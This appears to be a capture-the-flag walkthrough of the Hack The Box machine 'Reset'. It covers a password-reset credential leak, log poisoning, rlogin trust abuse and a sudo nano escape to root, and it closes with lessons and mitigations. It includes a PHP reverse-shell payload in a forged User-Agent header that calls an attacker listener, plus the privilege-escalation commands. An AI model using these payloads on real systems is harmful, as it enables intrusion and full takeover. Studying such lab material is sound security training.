# Reset

| | |
|---|---|
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Release / Retired** | - |
| **Date solved** | 2026-12-18 |
| **IP** | `10.129.2.167` |

## Summary

Reset is an Easy-rated Linux machine featuring a password reset functionality that leaks the new plaintext password in the server's response, bypassing the need for email access. A log poisoning vulnerability in an authenticated log-viewing feature allows arbitrary PHP execution via a forged `User-Agent` header, yielding a reverse shell as `www-data`. Enumeration of legacy Berkeley r-services (rlogin/rsh/rexec) reveals a trust relationship in `/etc/hosts.equiv` that grants the local user `sadm` passwordless authentication from any host claiming that username. A detached `tmux` session left running by `sadm` has the user's password sitting in its shell history, and a sudo rule permits `sadm` to run `nano` on a firewall reset script, which is exploited via the GTFOBins nano command-execution escape to obtain a root shell.

**Attack chain:** Nmap scan reveals HTTP, SSH, and r-services ports (512–514) → password reset endpoint leaks new password in plaintext response → authenticate as `admin` → log viewer dashboard allows arbitrary log file selection → Apache `access.log` poisoned via a PHP payload in the `User-Agent` header → reverse shell as `www-data` → `/etc/hosts.equiv` found to trust the `sadm` username over r-services → local `sadm` user created on attack box → `rlogin` in as `sadm` with no password → detached tmux session (`sadm_session`) discovered via `ps aux` → session's shell `history` reveals `sadm`'s password → `sudo -l` shows passwordless-adjacent rights to run `nano` on `/etc/firewall.sh` → GTFOBins nano exec-prompt escape (`Ctrl+R`, `Ctrl+X`, `reset; bash 1>&0 2>&0`) spawns a root shell.

## Tools used

- Nmap
- Burp Suite
- Netcat
- rsh-redone-client (rlogin)
- tmux

## Enumeration

### Port scan

```bash
nmap -sC -sV -p- -T4 -oN nmapscans/reset_machine 10.129.234.130
```

Notable results:

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 22 | SSH | OpenSSH 8.9 | |
| 80 | HTTP | Apache 2.4.52 | |
| 512 | exec | rexecd | Berkeley r-services — remote command execution |
| 513 | login | rlogind | Berkeley r-services — remote interactive login |
| 514 | shell | rshd | Berkeley r-services — remote shell access |

### Service enumeration

The three unusual ports (512, 513, 514) were identified as the legacy Berkeley r-commands suite, an older remote-access protocol family now largely superseded by SSH due to its weaker security model (host/user-based trust instead of key or password auth by default).

On the web root (port 80), the login form showed nothing conclusive under inspection in Burp Suite. The **Reset Password** form, however, behaved differently depending on the submitted username: an unknown username returned "User not found", while a valid one (`admin`) returned "Password reset successful!" alongside a timestamp.

Capturing this password reset request in Burp and forwarding it showed the server's response includes the username, the new password in plaintext (`new_password`), and a timestamp — e.g. `c150ce4c`. This is a direct leak of a valid credential with no further exploitation needed.

## Foothold

### Vulnerability

Logging in as `admin` with the leaked password exposed a dashboard allowing selection of a log source to view, with the request body containing a `file` parameter (e.g. `file=%2Fvar%2Flog%2Fsyslog`) indicating a file path — a candidate for local file inclusion.

Pointing this parameter at Apache's own access log (`file=%2Fvar%2Flog%2Fapache2%2Faccess.log`) successfully returned its contents, confirming the log viewer would display arbitrary files, including the web server's own access log — a path that can be poisoned, since the log records attacker-controlled request headers such as `User-Agent`.

### Exploitation

A test request with a modified `User-Agent` confirmed the value is reflected verbatim into the log file. Injecting PHP directly was first attempted with double-quoted `echo` syntax, which triggered a 500 error; switching to single quotes (`<?php echo 'PHP_EXECUTION_CONFIRMED'; ?>`) executed successfully, confirming PHP code embedded in the User-Agent is executed when the poisoned log is viewed through the LFI.

A reverse shell payload was then crafted:

```php
<?php $sock = fsockopen('10.10.14.231', 4444); $proc = proc_open('/bin/bash -i', array(0 => $sock, 1 => $sock, 2 => $sock), $pipes); ?>
```

This opens a TCP connection back to the attacker's listener and spawns an interactive bash process with its stdin/stdout/stderr (file descriptors 0/1/2) wired to that socket.

Forged request:

```
POST /dashboard.php HTTP/1.1
Host: 10.129.2.167
Content-Type: application/x-www-form-urlencoded
User-Agent: <?php $sock = fsockopen('10.10.14.231', 4444); $proc = proc_open('/bin/bash -i', array(0 => $sock, 1 => $sock, 2 => $sock), $pipes); ?>
Cookie: PHPSESSID=qs4h4n8tabv09mgbsvibdjauqh
Connection: keep-alive

file=%2Fvar%2Flog%2Fapache2%2Faccess.log
```

With a netcat listener running on port 4444, triggering the log viewer against the poisoned access log executed the embedded payload and returned a reverse shell running as `www-data`.

## Privilege escalation: user

Listing `/home` as `www-data` revealed a second local user, `sadm`, whose home directory contained the user flag.

Returning to the earlier port scan, the r-services were investigated further using `ss -tulnp`, confirming all three services were listening on all interfaces. Research into the protocol led to `/etc/hosts.equiv`, a legacy trust-configuration file for r-services. Its contents listed:

```
- root
- local
+ sadm
```

indicating `sadm` is a trusted username — any host connecting via r-services *as* `sadm` is authenticated with no password required.

Enumerating `sadm`'s running processes (`ps aux | grep sadm`) revealed a detached `tmux` session:

```
sadm   1209  0.0  0.1   8636  3944 ?   Ss   15:30   0:00 tmux new-session -d -s sadm_session
```

To reach this session, a local `sadm` user was created on the attacking machine and used to `rlogin` into the target, exploiting the host-equivalence trust:

```bash
sudo useradd sadm
sudo su - sadm
sudo apt install rsh-redone-client -y   # provides the rlogin client
rlogin 10.129.2.167
```

This granted an interactive shell as `sadm` on the target with no password prompt.

Listing and attaching to the discovered tmux session:

```bash
tmux ls
tmux a -t sadm_session
```

Reviewing the session's shell history exposed `sadm`'s password in plaintext:

```bash
history
```

```
sadm's password: 7lE2PAfVHfjz4HpE
```

## Privilege escalation: root

Running `sudo -l` as `sadm` revealed a sudo rule permitting:

```
(ALL) PASSWD: /usr/bin/nano /etc/firewall.sh
```

`/etc/firewall.sh` itself is a simple firewall-reset script (sets default iptables policies to `ACCEPT` and flushes all tables/chains) — not directly useful to edit, but the sudo rule grants elevated execution of `nano` on it.

Since `nano` supports an "Execute Command" feature (GTFOBins entry), it can be abused to spawn a shell inheriting the privileges `nano` was launched with (root, via `sudo`):

```bash
sudo /usr/bin/nano /etc/firewall.sh
```

Inside nano:

```
Ctrl+R
Ctrl+X
reset; bash 1>&0 2>&0
```

`Ctrl+R` opens the "Read File" prompt; `Ctrl+X` immediately after switches it into an "Execute Command" prompt. The command run (`reset; bash 1>&0 2>&0`) reinitializes the terminal state and explicitly rebinds the new bash process's stdout and stderr to the same file descriptor as stdin, ensuring the spawned shell's prompt and output are actually visible on the terminal rather than running blind.

This spawned a root shell beneath the nano interface. `whoami` confirmed `root`, and the final flag was retrieved from `/root/root.txt`.

## Lessons learned

- A password reset endpoint must never return the new password (or any credential material) in its response body — this bypasses the entire point of email-based verification.
- Legacy Berkeley r-services (rlogin/rsh/rexec) rely on host- and username-based trust rather than cryptographic authentication; `/etc/hosts.equiv` entries should be removed entirely in favor of SSH wherever possible.
- Any user-controlled HTTP header (User-Agent, Referer, X-Forwarded-For, etc.) that ends up in a log file is a log poisoning vector the moment an LFI/log-viewer feature can read that file back.
- Leaving a tmux session detached rather than closed preserves its shell history and screen state indefinitely — sensitive commands (including plaintext passwords) typed in a session remain recoverable by anyone who can attach to it.
- Granting `sudo` rights to a text editor (or any interactive program with a shell-out/exec feature) is equivalent to granting a root shell, regardless of which file the rule nominally restricts access to.

## Mitigations

- Never return newly generated credentials in an API/HTTP response; deliver resets only via a verified out-of-band channel (email, SMS).
- Decommission Berkeley r-services entirely; they predate modern authentication standards and have no place on a hardened system.
- Sanitize or reject control characters and script tags in any header value that is persisted to a log file, and never allow arbitrary attacker-controlled file paths to be read back through a web interface.
- Treat detached tmux/screen sessions as a sensitive artifact; terminate sessions when not in active use, and avoid typing credentials directly into an interactive shell that may persist unattended.
- Before granting `sudo` on any binary, check it against GTFOBins — if it offers a shell-out, file write, or read capability, scope the sudo rule more tightly (e.g. via a wrapper script with careful validation) or avoid the grant entirely.

## References

- [GTFOBins: nano](https://gtfobins.github.io/gtfobins/nano/)
- [hosts.equiv(5) — Linux manual page](https://man7.org/linux/man-pages/man5/hosts.equiv.5.html)

*Flags intentionally omitted.*
